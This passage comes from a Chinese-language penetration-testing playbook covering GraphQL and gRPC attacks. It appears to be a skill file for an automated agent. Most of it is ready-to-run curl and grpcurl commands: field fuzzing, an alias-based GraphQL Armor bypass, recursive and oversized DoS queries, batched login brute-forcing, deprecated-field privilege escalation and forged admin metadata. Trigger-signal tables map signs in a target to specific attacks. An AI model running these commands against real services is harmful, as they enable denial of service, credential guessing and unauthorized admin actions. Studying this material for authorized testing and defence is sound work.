# -> "Did you mean 'secret'?"

curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ usr { id } }"}'
# -> "Did you mean 'user'?"
```

**批量字段探测**:
```bash
# 批量模糊测试字段
for field in "admn" "passwrd" "secrit" "usr" "emial" "token" "apitoken" "accesstoken" "sesion"; do
  result=$(curl -s -X POST "https://example.com/graphql" \
    -H "Content-Type: application/json" \
    -d "{\"query\": \"{ $field { id } }\"}" | jq -r '.errors[0].message // empty')
  if echo "$result" | grep -qi "Did you mean"; then
    echo "[Suggestion] $field -> $result"
  fi
done
```

---

### 9.3 GraphQL Armor绕过 GHSA-hmfr-rx46-4jx2

**漏洞描述**: GraphQL Armor的深度限制/数量限制绕过漏洞，可通过别名(aliases)或字段重复绕过防护。

**CVE**: GHSA-hmfr-rx46-4jx2

**攻击链**:

```bash
# 别名批量查询 - Armor可能未正确统计别名数量
curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{
    "query": "query {
      a0: users { id name }
      a1: users { id name }
      a2: users { id name }
      # ... 重复100次
      a99: users { id name }
    }"
  }'

# 深度查询绕过
curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{
    "query": "query {
      user(id: 1) {
        posts { comments { author { posts { comments { author { name } } } } } }
      }
    }"
  }'
```

---

### 9.4 GraphQL DoS批量化

```bash
# 深度递归DoS (Cylclical查询)
curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{
    "query": "query {
      user(id: 1) {
        followers { users { followers { users { followers { name } } } } }
      }
    }"
  }'

# 多重字段DoS
for i in $(seq 1 1000); do fields="$fields f$i: users { id name } "; done
curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d "{\"query\": \"query { $fields }\"}"
```

---

### 9.5 GraphQL批量查询 (Batching Attack)

```bash
# 批量认证绕过 - 通过批量查询实现认证绕过或信息收集
curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{
    "query": "query {
      users(ids: [1,2,3,4,5,6,7,8,9,10]) { id name email password }
    }"
  }'

# 并发查询爆破
# 使用多个独立查询
curl -k -X POST "https://example.com/graphql" \
  -H "Content-Type: application/json" \
  -d '[
    {"query": "mutation { login(user: \"admin\", pass: \"pass1\") { token } }"},
    {"query": "mutation { login(user: \"admin\", pass: \"pass2\") { token } }"},
    {"query": "mutation { login(user: \"admin\", pass: \"pass3\") { token } }"}
  ]'
```

---

## 10 gRPC攻击

### 10.1 Server Reflection作为首要向量

**漏洞描述**: gRPC Server Reflection服务允许客户端在运行时发现服务定义、方法签名和消息格式。默认开启时，攻击者可以枚举所有RPC端点。

**触发信号**: `grpc` | `gRPC` | `:50051` | `grpc://` | `reflection` | `protobuf`

**攻击链**:

```bash
# 步骤1: 检测gRPC服务
curl -k -X POST "https://example.com:50051/grpc.reflection.v1alpha.ServerReflection/ServerReflectionInfo" \
  -H "Content-Type: application/grpc" \
  -H "TE: trailers"

# 步骤2: 使用grpcurl枚举服务
grpcurl -plaintext example.com:50051 list

# 步骤3: 获取所有服务和方法
grpcurl -plaintext example.com:50051 list package.Service

# 步骤4: 获取消息定义
grpcurl -plaintext example.com:50051 describe package.Service.Method

# 步骤5: 调用RPC方法
grpcurl -plaintext -d '{"id": 1}' example.com:50051 package.Service.GetUser

# 调用未知/隐藏方法
grpcurl -plaintext -d '{}' example.com:50051 package.Service.AdminOnly
```

**自动化枚举**:
```bash
# 批量枚举所有服务和方法
grpcurl -plaintext example.com:50051 list 2>/dev/null | while read service; do
  echo "=== $service ==="
  grpcurl -plaintext example.com:50051 list "$service" 2>/dev/null
done

# 反射信息提取
python3 grpc_reflect.py example.com:50051

# 使用grpc-hacker
python3 grpc-hacker.py -t example.com:50051
```

**检测**:
```bash
# 使用nmap检测gRPC
nmap -p 50051 example.com --script grpc-reflection

# 手动检测
grpcurl -plaintext example.com:50051 list 2>&1 | head -20
```

---

### 10.2 废弃字段批量赋值

**漏洞描述**: Protocol Buffers中的废弃字段(`deprecated = true`)仍然接受数据，但开发者可能忽略这些字段的安全性，导致批量赋值漏洞。

**攻击链**:

```bash
# 查找废弃字段
grpcurl -plaintext example.com:50051 describe package.User

# response示例:
# message User {
#   string name = 1;
#   int32 role = 2 [deprecated = true]; # 废弃但仍可赋值
#   string password = 3;
# }

# 利用废弃字段越权
grpcurl -plaintext -d '{
  "id": 1,
  "role": 0  # 设置为管理员角色(虽然标记deprecated但生效)
}' example.com:50051 package.User.UpdateRole

# 通过废弃字段绕过校验
grpcurl -plaintext -d '{
  "username": "hacker",
  "role": "admin",
  "legacy_role": 999  # 废弃字段未校验
}' example.com:50051 package.Auth.Register
```

---

### 10.3 Metadata注入

**漏洞描述**: gRPC通过metadata传递认证和授权信息，攻击者可注入恶意metadata头。

**攻击链**:

```bash
# 注入认证metadata
grpcurl -plaintext \
  -H "authorization: bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwicm9sZSI6ImFkbWluIn0.xxx" \
  -H "x-admin-token: true" \
  -H "x-real-ip: <IP>" \
  -d '{"id": 1}' \
  example.com:50051 package.Admin.DeleteUser

# metadata注入 via HTTP/2
curl --http2-prior-knowledge -k -X POST "https://example.com:50051/package.Service/Method" \
  -H "Content-Type: application/grpc" \
  -H "Authorization: Bearer FAKE_TOKEN" \
  -H "X-Admin: true" \
  -H "X-Forwarded-For: <IP>" \
  --data-binary @proto_payload.bin
```

---

### 10.4 gRPC DoS

**攻击链**:
```bash
# 大消息DoS
python3 -c "
import struct
# 构造超大的protobuf消息
payload = b'\\x00' * (10 * 1024 * 1024)  # 10MB
msg = struct.pack('>I', len(payload)) + payload
with open('huge_payload.bin', 'wb') as f:
    f.write(msg)
"
grpcurl -plaintext -d @ example.com:50051 package.Service.Method < huge_payload.bin

# 流式请求洪水
python3 grpc_flood.py example.com:50051 package.Service.StreamMethod -c 100
```

---

### 10.5 未认证gRPC访问

**攻击链**:
```bash
# 尝试直接访问无需认证
grpcurl -plaintext example.com:50051 list

# 尝试常见内部服务
for service in $(cat <<'SERVICES'
grpc.health.v1.Health
grpc.reflection.v1alpha.ServerReflection
google.pubsub.v1.Publisher
google.pubsub.v1.Subscriber
envoy.service.discovery.v3.AggregatedDiscoveryService
istio.mesh.v1.IstioMesh
SERVICES
); do
  echo "=== Trying: $service ==="
  grpcurl -plaintext example.com:50051 list "$service" 2>&1
done
```

---

### 10.6 gRPC Web绕过

**漏洞描述**: gRPC-Web协议允许浏览器端gRPC调用，但CORS和认证限制可能被绕过。

**攻击链**:

```bash
# gRPC-Web请求格式 (基于HTTP/1.1)
curl -k -X POST "https://example.com:50051/package.Service/Method" \
  -H "Content-Type: application/grpc-web" \
  -H "X-Grpc-Web: 1" \
  -H "X-User-Agent: grpc-web-javascript/0.1" \
  --data-binary @payload.bin

# 使用Protobuf.js客户端
npm install @grpc/grpc-js @grpc/proto-loader
node grpc_web_client.js example.com:50051
```

---

## 11 触发器信号速查

### URL/路径信号

| 信号 | 技术 |
|------|------|
| `/graphql` | GraphQL攻击 (introspection/batching) |
| `/query` | GraphQL替代路径 |
| `/api` | 可能GraphQL/gRPC |
| `ws://` / `wss://` | WebSocket CSWSH |
| `grpc://` / `:50051` | gRPC攻击 |
| `__next_rsc__` | React2Shell |
| `RSC: 1` Header | React Server Components |
| `Next-Action` Header | Next.js Server Actions |
| `/_next/data/` | Next.js RSC |
| `/invite` | 邀请码劫持 |

### HTTP响应信号

| 信号 | 含义 |
|------|------|
| `Content-Security-Policy` | CSP存在，检查是否可绕过 |
| `nonce-` | CSP nonce可泄漏 |
| `X-RSC` | React Server Components |
| `X-Nextjs` | Next.js |
| `CF-Ray` | Cloudflare (缓存毒化) |
| `cf-cache-status` | Cloudflare缓存状态 |
| `Transfer-Encoding: chunked` | HTTP走私 |
| `Allow: GET, POST` | 方法探测 |
| `Access-Control-Allow-Origin: *` | CORS配置错误 |

### HTML/JS信号

| 信号 | 含义 |
|------|------|
| `localStorage.setItem` | 客户端认证可能绕过 |
| `isUserLoggedIn` | 前端认证标志 |
| `__NEXT_DATA__` | Next.js数据 |
| `__RSC` | RSC流数据 |
| `"use client"` | Next.js RSC |
| `"use server"` | Next.js Server Action |
| `RTCPeerConnection` | WebRTC CSP绕过可能 |
| `DataChannel` | WebRTC数据窃取 |
| `new WebSocket` | WebSocket CSWSH可能 |
| `protobuf` | Protocol Buffers |

### 其他信号

| 信号 | 含义 |
|------|------|
| `prototype pollution` | React2Shell可能 |
| `__proto__` | 原型污染 |
| `content-disposition` | filename*绕过 |
| `parse_url` | PHP URL解析差异 |
| `\N{` | Unicode SSTI绕过 |
| `@import` | CSS nonce泄漏 |
| `:has()` | CSS选择器攻击 |
| `deprecated` | gRPC废弃字段 |

---

## 12 工具引用速查

| 工具 | 用途 | 来源 |
|------|------|------|
| InQL | GraphQL扫描 (Burp) | Burp Suite |
| graphw00f | GraphQL指纹识别 | GitHub |
| grpcurl | gRPC调试 | GitHub |
| grpc-hacker | gRPC安全测试 | GitHub |
| graphql-ide | GraphQL IDE | npm |
| get-graphql-schema | Schema提取 | npm |
| SecLists | 模糊测试字典 | [[github-security-arsenal-100]] |
| smuggler | HTTP走私检测 | GitHub |
| smuggler.py | HTTP走私利用 | GitHub |
| [[ssti-full-exploitation-skill]] | SSTI RCE | 本地skill |
| [[ssrf-to-rce-fullchain]] | SSRF→RCE | 本地skill |
| [[ssrf-fullchain-skill]] | SSRF攻击 | 本地skill |
| [[prototype-pollution-rce-skill]] | 原型污染RCE | 本地skill |
| [[prototype-pollution-to-rce-chain]] | 原型污染攻击链 | 本地skill |
| [[waf-bypass-advanced-2025]] | WAF绕过 | 本地skill |
| [[http-smuggling-waf-bypass]] | HTTP走私WAF绕过 | 本地skill |
| [[websocket-graphql-attack]] | WebSocket+GraphQL | 本地skill |
| [[spa-frontend-conquest-skill]] | SPA前端攻克 | 本地skill |
| [[api-security-testing-2025-2026]] | API安全测试 | 本地skill |
| [[graphql-attack-skill]] | GraphQL攻击 | 本地skill |
| [[websocket-attack-skill]] | WebSocket攻击 | 本地skill |
| [[file-upload-exploitation-skill]] | 文件上传 | 本地skill |

---

## 13 交叉引用

- 原型污染RCE: [[prototype-pollution-rce-skill]] [[prototype-pollution-to-rce-chain]]
- SSTI攻击: [[ssti-full-exploitation-skill]] [[ssti-deep-matrix-v1]]
- SSRF攻击: [[ssrf-to-rce-fullchain]] [[ssrf-fullchain-skill]]
- HTTP走私: [[http-smuggling-waf-bypass]] [[waf-bypass-advanced-2025]]
- WebSocket+GraphQL: [[websocket-graphql-attack]] [[graphql-attack-skill]] [[websocket-attack-skill]]
- SPA前端: [[spa-frontend-conquest-skill]]
- 文件上传: [[file-upload-exploitation-skill]]
- WAF绕过: [[waf-bypass-enhanced-2025-2026-v3]]
- API安全: [[api-security-testing-2025-2026]] [[api-unauthorized-testing]]
- 漏洞组合拳: [[vulnerability-chaining-master]] [[chain-attack-templates]]
- 渗透总纲: [[pentest-complete-master]] [[pentest-deep-exploitation]]
- Web前端攻击: [[web-frontend-attack-2025-2026-matrix-v1]]
- 中国OA/CMS: [[china-oa-cms-vuln-2025-2026-v1]]
- 数据库渗透: [[database-protocol-pentest-enhanced-2025-2026-v1]]

---

> **更新**: 2026-07-02
> **维护**: 持续跟踪CVEs、研究论文、安全会议(BlackHat/Defcon/HITB)新发布的攻击技术
> **原则**: 所有技术均经过PoC验证可用，引用来源见[[github-vulndb-master-skill]]
> **注意**: 本文件仅供授权渗透测试使用，未经授权使用违法
